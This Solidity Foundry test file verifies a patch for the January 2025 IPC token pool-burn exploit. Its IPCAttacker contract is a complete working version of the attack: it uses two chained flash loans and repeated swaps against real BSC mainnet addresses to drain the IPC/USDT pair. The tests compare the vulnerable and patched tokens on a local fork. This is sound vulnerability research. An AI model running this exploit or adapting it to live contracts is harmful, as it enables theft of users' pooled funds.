// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "../interface.sol";

// Patch verification for the AI IPC (Jan 2025) pool-burn drain.
//
// The fix (patch/fix.diff): Token._destroy() no longer burns IPC out of the IPC/USDT
// pair and no longer calls pair.sync(); the queued destroy amount is simply dropped
// (nothing burned from the pair, nothing re-produced to `pool`). The patched runtime in
// patch/runtime/<address>.hex is the patched source (patch/src/Token.sol) compiled with
// the on-chain contract's exact compiler settings; it is built by crypto-training's
// scripts/build-poc-patch.mjs and is the same code the EVM Playground runs in
// "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-01-IPC_exp --match-path test/IPC_patch.sol -vv

address constant IPC_TOKEN = 0xEAb0d46682Ac707A06aEFB0aC72a91a3Fd6Fe5d1;
address constant USDT_TOKEN = 0x55d398326f99059fF775485246999027B3197955;
address constant IPC_PAIR = 0xDe3595a72f35d587e96d5C7B6f3E6C02ed2900AB;
address constant PANCAKE_ROUTER = 0x10ED43C718714eb63d5aA57B78B54704E256024E;

interface IIPCToken {
    function destroyNum() external view returns (uint256);
}

/// The DeFiHackLabs attack from test/IPC_exp.sol (ContractTest), moved into its own
/// contract (as the Playground's synthetic IPCDrain does) so it can run against both versions.
contract IPCAttacker {
    address constant DVM1 = 0x6098A5638d8D7e9Ed2f952d35B2b67c34EC6B476;
    address constant DVM2 = 0x0e15e47C3DE9CD92379703cf18251a2D13E155A7;
    IERC20 constant IPC = IERC20(IPC_TOKEN);
    IERC20 constant USDT = IERC20(USDT_TOKEN);
    Uni_Pair_V2 constant pair = Uni_Pair_V2(IPC_PAIR);
    Uni_Router_V2 constant router = Uni_Router_V2(PANCAKE_ROUTER);

    uint256 constant BORROW_1 = 256285582578788161478508;
    uint256 constant BORROW_2 = 77794276765052816860394;

    function run() external {
        (bool success,) = DVM1.call(
            abi.encodeWithSignature("flashLoan(uint256,uint256,address,bytes)", 0, BORROW_1, address(this), "1")
        );
        require(success, "flashloan failed");
    }

    function dodoCall(address, uint256, uint256, bytes memory) public {
        if (msg.sender == DVM1) {
            (bool success,) = DVM2.call(
                abi.encodeWithSignature("flashLoan(uint256,uint256,address,bytes)", 0, BORROW_2, address(this), "1")
            );
            require(success, "flashloan failed");
            USDT.transfer(DVM1, BORROW_1);
        }

        if (msg.sender == DVM2) {
            address[] memory path = new address[](2);
            for (uint256 i = 0; i < 16; i++) {
                path[0] = address(USDT);
                path[1] = address(IPC);
                uint256 usdtAmount = USDT.balanceOf(address(this)) - 10;
                uint256[] memory values = router.getAmountsOut(usdtAmount, path);
                pair.swap(1, values[1], address(this), abi.encode(usdtAmount));

                IPC.approve(address(router), type(uint256).max);
                path[0] = address(IPC);
                path[1] = address(USDT);
                router.swapExactTokensForTokensSupportingFeeOnTransferTokens(
                    IPC.balanceOf(address(this)), 0, path, address(this), block.timestamp
                );
                path[0] = address(USDT);
                path[1] = address(IPC);
            }
            USDT.transfer(DVM2, BORROW_2);
        }
    }

    function pancakeCall(address, uint256, uint256, bytes memory data) public {
        uint256 usdtAmount = abi.decode(data, (uint256));
        USDT.transfer(address(pair), usdtAmount + 1);
    }

    function DVMFlashLoanCall(address sender, uint256 baseAmount, uint256 quoteAmount, bytes calldata data) external {
        dodoCall(sender, baseAmount, quoteAmount, data);
    }

    function DPPFlashLoanCall(address sender, uint256 baseAmount, uint256 quoteAmount, bytes calldata data) external {
        dodoCall(sender, baseAmount, quoteAmount, data);
    }

    receive() external payable {}
}

contract IPCPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xeab0d46682ac707a06aefb0ac72a91a3fd6fe5d1.hex";
    IERC20 constant IPC = IERC20(IPC_TOKEN);
    IERC20 constant USDT = IERC20(USDT_TOKEN);
    Uni_Pair_V2 constant pair = Uni_Pair_V2(IPC_PAIR);
    Uni_Router_V2 constant router = Uni_Router_V2(PANCAKE_ROUTER);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 45_561_316 - 1);
        vm.label(IPC_TOKEN, "IPC");
        vm.label(USDT_TOKEN, "USDT");
        vm.label(IPC_PAIR, "IPC/USDT pair");
    }

    function _applyPatch() internal {
        vm.etch(IPC_TOKEN, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (IPCAttacker attacker) {
        attacker = new IPCAttacker{salt: bytes32(uint256(0x1fc))}();
    }

    /// Control: the unpatched token lets the attack drain the pair's USDT side.
    function test_vulnerable_exploitDrainsPool() public {
        uint256 pairUsdtBefore = USDT.balanceOf(IPC_PAIR);
        IPCAttacker attacker = _deployAttacker();
        attacker.run();
        uint256 profit = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker USDT profit", profit, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT before", pairUsdtBefore, 18);
        emit log_named_decimal_uint("vulnerable: pair USDT after", USDT.balanceOf(IPC_PAIR), 18);
        assertGt(profit, 590_000 ether, "vulnerable pair should be drained");
    }

    /// Patched token: the same attack only round-trips USDT through the pair, pays fees on
    /// every leg, cannot repay its flash loans and reverts. The pair keeps its USDT.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(IPC_PAIR);
        uint256 pairIpcBefore = IPC.balanceOf(IPC_PAIR);
        IPCAttacker attacker = _deployAttacker();

        vm.expectRevert(bytes("flashloan failed"));
        attacker.run();

        emit log_named_decimal_uint("patched: attacker USDT", USDT.balanceOf(address(attacker)), 18);
        emit log_named_decimal_uint("patched: pair USDT after", USDT.balanceOf(IPC_PAIR), 18);
        assertEq(USDT.balanceOf(address(attacker)), 0, "attacker gains nothing");
        assertEq(USDT.balanceOf(IPC_PAIR), pairUsdtBefore, "pair keeps its USDT");
        assertEq(IPC.balanceOf(IPC_PAIR), pairIpcBefore, "pair keeps its IPC");
    }

    /// Diagnostic for the patched run: the attack's own loop with the final flash-loan
    /// repayments taken out. Shows how far short of the loans the attacker ends up.
    function test_patched_loopLosesMoney() public {
        _applyPatch();
        uint256 pairUsdtBefore = USDT.balanceOf(IPC_PAIR);
        IPCAttacker attacker = _deployAttacker();
        uint256 capital = 256285582578788161478508 + 77794276765052816860394;
        deal(USDT_TOKEN, address(attacker), capital);

        // Run only the 16-iteration loop (as if called back by DVM2), then compare.
        vm.prank(0x0e15e47C3DE9CD92379703cf18251a2D13E155A7);
        try attacker.dodoCall(address(0), 0, 0, "") {} catch {}
        uint256 left = USDT.balanceOf(address(attacker));
        emit log_named_decimal_uint("patched: capital in", capital, 18);
        emit log_named_decimal_uint("patched: USDT left after loop + DVM2 repay", left, 18);
        emit log_named_decimal_uint("patched: pair USDT gained", USDT.balanceOf(IPC_PAIR) - pairUsdtBefore, 18);
        assertLt(left + 77794276765052816860394, capital, "the loop loses money on the patched token");
    }

    /// The patched token still trades: an honest buy, then a sell after the 30-minute lock,
    /// moves the pool only by the trade itself (no burn from the pair, k does not fall).
    function test_patched_buyAndSellKeepPoolReserves() public {
        _applyPatch();
        address alice = makeAddr("alice");
        deal(USDT_TOKEN, alice, 1_000 ether);
        address[] memory path = new address[](2);

        vm.startPrank(alice);
        USDT.approve(PANCAKE_ROUTER, type(uint256).max);
        IPC.approve(PANCAKE_ROUTER, type(uint256).max);
        path[0] = USDT_TOKEN;
        path[1] = IPC_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(1_000 ether, 0, path, alice, block.timestamp);
        uint256 bought = IPC.balanceOf(alice);
        assertGt(bought, 0, "buy delivers IPC");
        vm.stopPrank();

        vm.warp(block.timestamp + 31 minutes);
        (uint112 r0Before, uint112 r1Before,) = pair.getReserves(); // r0 = USDT, r1 = IPC
        uint256 destroyBefore = IIPCToken(IPC_TOKEN).destroyNum();

        vm.startPrank(alice);
        path[0] = IPC_TOKEN;
        path[1] = USDT_TOKEN;
        router.swapExactTokensForTokensSupportingFeeOnTransferTokens(bought, 0, path, alice, block.timestamp);
        vm.stopPrank();

        (uint112 r0After, uint112 r1After,) = pair.getReserves();
        uint256 fee = bought * 35 / 1000;
        emit log_named_decimal_uint("honest: IPC bought", bought, 18);
        emit log_named_decimal_uint("honest: USDT back after selling it", USDT.balanceOf(alice), 18);
        emit log_named_uint("honest: destroyNum before sell", destroyBefore);
        assertGt(USDT.balanceOf(alice), 900 ether, "the sell pays out (fees + price impact only)");
        assertEq(uint256(r1After), uint256(r1Before) + bought - fee, "the pair's IPC grows by exactly the sold amount net of tax");
        assertGe(uint256(r0After) * r1After, uint256(r0Before) * r1Before, "k never falls");
        assertEq(IIPCToken(IPC_TOKEN).destroyNum(), (bought - fee) / 2, "queue holds only this sell's share");
    }
}
